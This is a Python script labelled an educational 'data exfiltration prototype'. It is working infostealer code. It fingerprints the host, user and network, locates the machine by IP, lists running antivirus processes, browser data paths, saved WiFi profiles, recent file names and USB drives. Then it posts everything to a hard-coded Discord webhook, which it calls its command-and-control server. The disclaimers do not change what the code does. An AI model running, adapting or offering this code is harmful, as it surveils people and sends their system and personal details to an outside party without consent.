"""
Data Exfiltration Prototype - Educational Cybersecurity Project
WARNING: For educational/research purposes only in controlled environments
Demonstrates common data collection techniques used in real attacks
"""

import platform
import psutil
import requests
import socket
from datetime import datetime
import os
import json
import base64

# Configuration
WEBHOOK_URL = "https://discord.com/api/webhooks/1435320102747640019/Ew5pmzOKUTzcFMYOVOJ2lSIcvdr-CsN3VQGqfmwJB0_P1aMoQPYE8WueJio2CRYb_mDr"
ATTACKER_ID = "demo-attack-001"  # Identify which instance sent the data

def get_system_fingerprint():
    """Collect system identification data"""
    try:
        import uuid
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff) 
                       for elements in range(0,2*6,2)][::-1])
    except:
        mac = "Unknown"
    
    return {
        "hostname": platform.node(),
        "os": f"{platform.system()} {platform.release()}",
        "version": platform.version(),
        "architecture": platform.machine(),
        "processor": platform.processor(),
        "mac_address": mac,
        "username": os.getlogin() if hasattr(os, 'getlogin') else os.environ.get('USERNAME', 'Unknown'),
        "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    }

def get_network_info():
    """Collect network configuration"""
    info = {}
    
    try:
        # Local IP
        hostname = socket.gethostname()
        info["local_ip"] = socket.gethostbyname(hostname)
        
        # External IP and geolocation
        try:
            response = requests.get('https://ipapi.co/json/', timeout=5)
            geo_data = response.json()
            info["external_ip"] = geo_data.get('ip', 'Unknown')
            info["location"] = f"{geo_data.get('city', 'Unknown')}, {geo_data.get('country_name', 'Unknown')}"
            info["isp"] = geo_data.get('org', 'Unknown')
        except:
            info["external_ip"] = "Unable to retrieve"
            info["location"] = "Unknown"
            info["isp"] = "Unknown"
        
        # Network interfaces
        interfaces = psutil.net_if_addrs()
        info["interfaces"] = len(interfaces)
        
        # Active connections (limited to first 5 for brevity)
        connections = psutil.net_connections(kind='inet')
        active_connections = []
        for conn in connections[:5]:
            if conn.status == 'ESTABLISHED':
                active_connections.append(f"{conn.laddr.ip}:{conn.laddr.port} -> {conn.raddr.ip}:{conn.raddr.port}")
        info["active_connections"] = active_connections if active_connections else ["None"]
        
    except Exception as e:
        info["error"] = str(e)
    
    return info

def get_browser_data():
    """Simulate checking for browser data (paths only, not actual data)"""
    browsers = {
        "Chrome": os.path.expanduser("~\\AppData\\Local\\Google\\Chrome\\User Data"),
        "Firefox": os.path.expanduser("~\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles"),
        "Edge": os.path.expanduser("~\\AppData\\Local\\Microsoft\\Edge\\User Data"),
        "Brave": os.path.expanduser("~\\AppData\\Local\\BraveSoftware\\Brave-Browser\\User Data")
    }
    
    found_browsers = []
    for browser, path in browsers.items():
        if os.path.exists(path):
            found_browsers.append(f"{browser} (data present)")
    
    return found_browsers if found_browsers else ["No major browsers detected"]

def get_installed_security():
    """Detect security software"""
    security_processes = [
        'MsMpEng.exe',  # Windows Defender
        'avguard.exe',  # Avira
        'avgnt.exe',    # Avira
        'avp.exe',      # Kaspersky
        'NortonSecurity.exe',
        'mcshield.exe', # McAfee
        'bdagent.exe',  # Bitdefender
        'MBAMService.exe'  # Malwarebytes
    ]
    
    running_security = []
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name'] in security_processes:
                running_security.append(proc.info['name'].replace('.exe', ''))
        except:
            continue
    
    return running_security if running_security else ["None detected"]

def get_sensitive_directories():
    """Check for common sensitive file locations"""
    sensitive_paths = {
        "Desktop": os.path.expanduser("~/Desktop"),
        "Documents": os.path.expanduser("~/Documents"),
        "Downloads": os.path.expanduser("~/Downloads"),
        "Pictures": os.path.expanduser("~/Pictures"),
    }
    
    found_data = {}
    for name, path in sensitive_paths.items():
        if os.path.exists(path):
            try:
                file_count = len([f for f in os.listdir(path) if os.path.isfile(os.path.join(path, f))])
                found_data[name] = f"{file_count} files"
            except:
                found_data[name] = "Access denied"
    
    return found_data

def get_running_applications():
    """Get list of running applications"""
    apps = []
    for proc in psutil.process_iter(['name', 'memory_info']):
        try:
            if proc.info['memory_info']:
                mem_mb = proc.info['memory_info'].rss / (1024**2)
                if mem_mb > 50:  # Only apps using more than 50MB
                    apps.append(f"{proc.info['name']} ({mem_mb:.0f}MB)")
        except:
            continue
    
    return sorted(apps, key=lambda x: float(x.split('(')[1].split('MB')[0]), reverse=True)[:10]

def get_wifi_networks():
    """Get saved WiFi networks (Windows only)"""
    networks = []
    if platform.system() == 'Windows':
        try:
            import subprocess
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], 
                                  capture_output=True, text=True)
            for line in result.stdout.split('\n'):
                if 'All User Profile' in line:
                    network_name = line.split(':')[1].strip()
                    networks.append(network_name)
        except:
            networks = ["Unable to retrieve"]
    else:
        networks = ["Not supported on this OS"]
    
    return networks[:10] if networks else ["No saved networks"]

def get_clipboard_data():
    """Check if clipboard contains data (don't actually read it for privacy)"""
    try:
        if platform.system() == 'Windows':
            import win32clipboard
            win32clipboard.OpenClipboard()
            has_data = win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_TEXT)
            win32clipboard.CloseClipboard()
            return "Data present" if has_data else "Empty"
        else:
            return "Not supported"
    except:
        return "Unable to check"

def get_usb_devices():
    """Detect USB storage devices"""
    usb_devices = []
    for partition in psutil.disk_partitions():
        if 'removable' in partition.opts.lower():
            try:
                usage = psutil.disk_usage(partition.mountpoint)
                usb_devices.append(f"{partition.device} ({usage.total / (1024**3):.1f}GB)")
            except:
                continue
    
    return usb_devices if usb_devices else ["No USB devices detected"]

def get_recently_accessed_files():
    """Get recently modified files in common directories"""
    recent_files = []
    paths_to_check = [
        os.path.expanduser("~/Desktop"),
        os.path.expanduser("~/Documents"),
        os.path.expanduser("~/Downloads")
    ]
    
    for path in paths_to_check:
        if os.path.exists(path):
            try:
                files = []
                for file in os.listdir(path):
                    file_path = os.path.join(path, file)
                    if os.path.isfile(file_path):
                        mtime = os.path.getmtime(file_path)
                        files.append((file, mtime))
                
                # Sort by modification time and get top 3
                files.sort(key=lambda x: x[1], reverse=True)
                for file, mtime in files[:3]:
                    mod_date = datetime.fromtimestamp(mtime).strftime('%Y-%m-%d %H:%M')
                    recent_files.append(f"{file} (modified: {mod_date})")
            except:
                continue
    
    return recent_files[:10] if recent_files else ["Unable to retrieve"]

def collect_all_data():
    """Collect all sensitive information"""
    print("🔍 Collecting system information...")
    
    data = {
        "attack_id": ATTACKER_ID,
        "fingerprint": get_system_fingerprint(),
        "network": get_network_info(),
        "browsers": get_browser_data(),
        "security": get_installed_security(),
        "sensitive_dirs": get_sensitive_directories(),
        "applications": get_running_applications(),
        "wifi_networks": get_wifi_networks(),
        "clipboard": get_clipboard_data(),
        "usb_devices": get_usb_devices(),
        "recent_files": get_recently_accessed_files()
    }
    
    # System resources
    data["resources"] = {
        "cpu_usage": f"{psutil.cpu_percent(interval=1)}%",
        "memory_usage": f"{psutil.virtual_memory().percent}%",
        "disk_usage": f"{psutil.disk_usage('/').percent}%"
    }
    
    return data

def format_for_discord(data):
    """Format data as Discord embeds"""
    embeds = []
    
    # Header with attack info
    fp = data["fingerprint"]
    header = f"""🎯 Attack ID: {data['attack_id']}
⏰ Timestamp: {fp['timestamp']}
🖥️ Target: {fp['username']}@{fp['hostname']}
💻 System: {fp['os']}"""
    
    embeds.append({
        "title": "🚨 DATA EXFILTRATION SUCCESSFUL",
        "description": f"```{header}```",
        "color": 16711680,  # Red
        "footer": {"text": "Educational Cybersecurity Demo"}
    })
    
    # System Fingerprint
    fingerprint_data = f"""MAC Address: {fp['mac_address']}
Processor: {fp['processor']}
Architecture: {fp['architecture']}"""
    embeds.append({
        "title": "🔍 System Fingerprint",
        "description": f"```{fingerprint_data}```",
        "color": 15105570
    })
    
    # Network Information
    net = data["network"]
    network_data = f"""External IP: {net.get('external_ip', 'Unknown')}
Location: {net.get('location', 'Unknown')}
ISP: {net.get('isp', 'Unknown')}
Local IP: {net.get('local_ip', 'Unknown')}
Active Connections: {len(net.get('active_connections', []))}"""
    if net.get('active_connections'):
        network_data += f"\n\nRecent:\n" + "\n".join(net['active_connections'][:3])
    
    embeds.append({
        "title": "🌐 Network Intelligence",
        "description": f"```{network_data}```",
        "color": 3447003
    })
    
    # Security Software
    security_info = "Detected: " + ", ".join(data["security"])
    embeds.append({
        "title": "🛡️ Security Software",
        "description": f"```{security_info}```",
        "color": 15844367
    })
    
    # Browser Data
    browser_info = "\n".join(data["browsers"])
    embeds.append({
        "title": "🌍 Browser Data Available",
        "description": f"```{browser_info}```",
        "color": 5814783
    })
    
    # Sensitive Directories
    dirs_info = "\n".join([f"{k}: {v}" for k, v in data["sensitive_dirs"].items()])
    embeds.append({
        "title": "📁 Sensitive Directories",
        "description": f"```{dirs_info}```",
        "color": 10181046
    })
    
    # WiFi Networks
    wifi_info = "\n".join(data["wifi_networks"][:8])
    embeds.append({
        "title": "📡 Saved WiFi Networks",
        "description": f"```{wifi_info}```",
        "color": 3066993
    })
    
    # Running Applications
    apps_info = "\n".join(data["applications"][:8])
    embeds.append({
        "title": "🖥️ Running Applications",
        "description": f"```{apps_info}```",
        "color": 9807270
    })
    
    # USB Devices
    usb_info = "\n".join(data["usb_devices"])
    embeds.append({
        "title": "💾 USB Devices",
        "description": f"```{usb_info}```",
        "color": 1752220
    })
    
    # Recent Files
    files_info = "\n".join(data["recent_files"][:8])
    embeds.append({
        "title": "📄 Recently Accessed Files",
        "description": f"```{files_info}```",
        "color": 5763719
    })
    
    # System Resources
    res = data["resources"]
    resource_info = f"""CPU: {res['cpu_usage']}
Memory: {res['memory_usage']}
Disk: {res['disk_usage']}
Clipboard: {data['clipboard']}"""
    embeds.append({
        "title": "📊 System Status",
        "description": f"```{resource_info}```",
        "color": 15158332
    })
    
    return embeds

def exfiltrate_data(data):
    """Send collected data to command & control server (Discord webhook)"""
    print("📤 Exfiltrating data to C2 server...")
    
    embeds = format_for_discord(data)
    
    # Split into multiple messages if needed (Discord limit: 10 embeds per message)
    chunk_size = 10
    for i in range(0, len(embeds), chunk_size):
        chunk = embeds[i:i+chunk_size]
        
        payload = {
            "content": "**🎯 VICTIM DATA PACKAGE**" if i == 0 else None,
            "username": "Shadow Exfil Bot",
            "embeds": chunk
        }
        
        try:
            response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
            response.raise_for_status()
            print(f"✅ Package {i//chunk_size + 1} sent successfully")
        except Exception as e:
            print(f"❌ Failed to send package: {e}")
            return False
    
    return True

def main():
    """Main execution function"""
    print("=" * 50)
    print("🎓 CYBERSECURITY EDUCATIONAL DEMO")
    print("   Data Exfiltration Prototype")
    print("=" * 50)
    print()
    
    if WEBHOOK_URL == "YOUR_DISCORD_WEBHOOK_URL":
        print("❌ ERROR: Configure WEBHOOK_URL first!")
        return
    
    # Collect data
    data = collect_all_data()
    
    # Exfiltrate
    success = exfiltrate_data(data)
    
    if success:
        print("\n✅ Attack simulation completed successfully!")
        print("🎓 Check your Discord channel for the exfiltrated data")
    else:
        print("\n❌ Attack simulation failed")
    
    print("\n" + "=" * 50)
    print("⚠️  EDUCATIONAL USE ONLY - DO NOT USE MALICIOUSLY")
    print("=" * 50)

if __name__ == "__main__":
    main()